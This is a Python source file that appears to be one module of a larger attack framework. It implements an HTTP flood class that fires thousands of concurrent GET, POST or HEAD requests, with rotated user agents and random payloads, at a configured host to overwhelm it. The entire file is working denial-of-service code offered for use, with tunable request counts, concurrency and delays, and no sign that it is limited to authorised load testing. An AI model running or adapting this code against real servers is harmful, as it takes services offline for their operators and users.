#!/usr/bin/env python3
"""
HTTP Flood Attack Module
Sends multiple HTTP requests to overwhelm the target server
"""

import time
import random
import string
import aiohttp
import asyncio
from typing import Dict, Any
from .base_attack import BaseAttack

class HTTPFloodAttack(BaseAttack):
    """HTTP Flood Attack Implementation"""
    
    def __init__(self):
        super().__init__()
        self.session = None
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 14_7_1 like Mac OS X) AppleWebKit/605.1.15',
            'Mozilla/5.0 (Android 11; Mobile; rv:68.0) Gecko/68.0 Firefox/88.0'
        ]
    
    def get_name(self) -> str:
        return "HTTP Flood Attack"
    
    def get_description(self) -> str:
        return "Sends multiple HTTP requests to overwhelm the target server with traffic"
    
    def get_parameters(self) -> Dict[str, Any]:
        return {
            'request_count': {
                'type': 'int',
                'default': 1000,
                'min': 100,
                'max': 10000,
                'description': 'Number of requests to send'
            },
            'concurrent_requests': {
                'type': 'int',
                'default': 50,
                'min': 10,
                'max': 200,
                'description': 'Number of concurrent requests'
            },
            'request_delay': {
                'type': 'float',
                'default': 0.01,
                'min': 0.001,
                'max': 1.0,
                'description': 'Delay between requests (seconds)'
            },
            'method': {
                'type': 'select',
                'options': ['GET', 'POST', 'HEAD'],
                'default': 'GET',
                'description': 'HTTP method to use'
            },
            'payload_size': {
                'type': 'int',
                'default': 1024,
                'min': 100,
                'max': 10000,
                'description': 'Size of POST payload in bytes'
            }
        }
    
    def _execute_attack(self) -> None:
        """Execute HTTP flood attack"""
        try:
            # Get parameters
            request_count = self.params.get('request_count', 1000)
            concurrent_requests = self.params.get('concurrent_requests', 50)
            request_delay = self.params.get('request_delay', 0.01)
            method = self.params.get('method', 'GET')
            payload_size = self.params.get('payload_size', 1024)
            
            # Create async event loop
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            
            # Run the attack
            loop.run_until_complete(
                self._run_http_flood(
                    request_count,
                    concurrent_requests,
                    request_delay,
                    method,
                    payload_size
                )
            )
            
            loop.close()
            
        except Exception as e:
            self._add_error(f"HTTP flood execution error: {str(e)}")
    
    async def _run_http_flood(self, request_count: int, concurrent_requests: int, 
                             request_delay: float, method: str, payload_size: int):
        """Run HTTP flood attack asynchronously"""
        try:
            # Create session
            timeout = aiohttp.ClientTimeout(total=10)
            async with aiohttp.ClientSession(timeout=timeout) as session:
                self.session = session
                
                # Create semaphore to limit concurrent requests
                semaphore = asyncio.Semaphore(concurrent_requests)
                
                # Create tasks
                tasks = []
                for i in range(request_count):
                    if not self.is_running:
                        break
                    
                    task = asyncio.create_task(
                        self._send_request(semaphore, method, payload_size)
                    )
                    tasks.append(task)
                    
                    # Add delay between task creation
                    if request_delay > 0:
                        await asyncio.sleep(request_delay)
                
                # Wait for all tasks to complete
                if tasks:
                    await asyncio.gather(*tasks, return_exceptions=True)
                    
        except Exception as e:
            self._add_error(f"HTTP flood async error: {str(e)}")
    
    async def _send_request(self, semaphore: asyncio.Semaphore, method: str, payload_size: int):
        """Send individual HTTP request"""
        async with semaphore:
            try:
                if not self.is_running:
                    return
                
                # Prepare headers
                headers = {
                    'User-Agent': random.choice(self.user_agents),
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                    'Accept-Language': 'en-US,en;q=0.5',
                    'Accept-Encoding': 'gzip, deflate',
                    'Connection': 'keep-alive',
                    'Cache-Control': 'no-cache'
                }
                
                # Prepare URL
                protocol = 'https' if self.target.get('use_ssl', False) else 'http'
                url = f"{protocol}://{self.target['host']}:{self.target['port']}"
                
                # Add path if specified
                if self.target.get('path'):
                    url += self.target['path']
                
                # Prepare payload for POST requests
                data = None
                if method == 'POST' and payload_size > 0:
                    data = self._generate_payload(payload_size)
                
                # Send request
                start_time = time.time()
                
                if method == 'GET':
                    async with self.session.get(url, headers=headers) as response:
                        await self._handle_response(response, start_time)
                elif method == 'POST':
                    async with self.session.post(url, headers=headers, data=data) as response:
                        await self._handle_response(response, start_time)
                elif method == 'HEAD':
                    async with self.session.head(url, headers=headers) as response:
                        await self._handle_response(response, start_time)
                
                # Update statistics
                self._update_stats(packets=1, bytes=len(str(headers)) + (len(data) if data else 0))
                
            except Exception as e:
                self._add_error(f"Request error: {str(e)}")
    
    async def _handle_response(self, response, start_time: float):
        """Handle HTTP response"""
        try:
            response_time = (time.time() - start_time) * 1000  # Convert to milliseconds
            
            # Log response details
            if response.status < 400:
                # Successful response
                pass
            else:
                # Error response
                self._add_error(f"HTTP {response.status}: {response.reason}")
                
        except Exception as e:
            self._add_error(f"Response handling error: {str(e)}")
    
    def _generate_payload(self, size: int) -> str:
        """Generate random payload data"""
        chars = string.ascii_letters + string.digits + string.punctuation
        return ''.join(random.choice(chars) for _ in range(size))
    
    def stop(self) -> None:
        """Stop the attack and cleanup"""
        super().stop()
        
        # Close session if exists
        if self.session:
            try:
                if not self.session.closed:
                    asyncio.create_task(self.session.close())
            except:
                pass
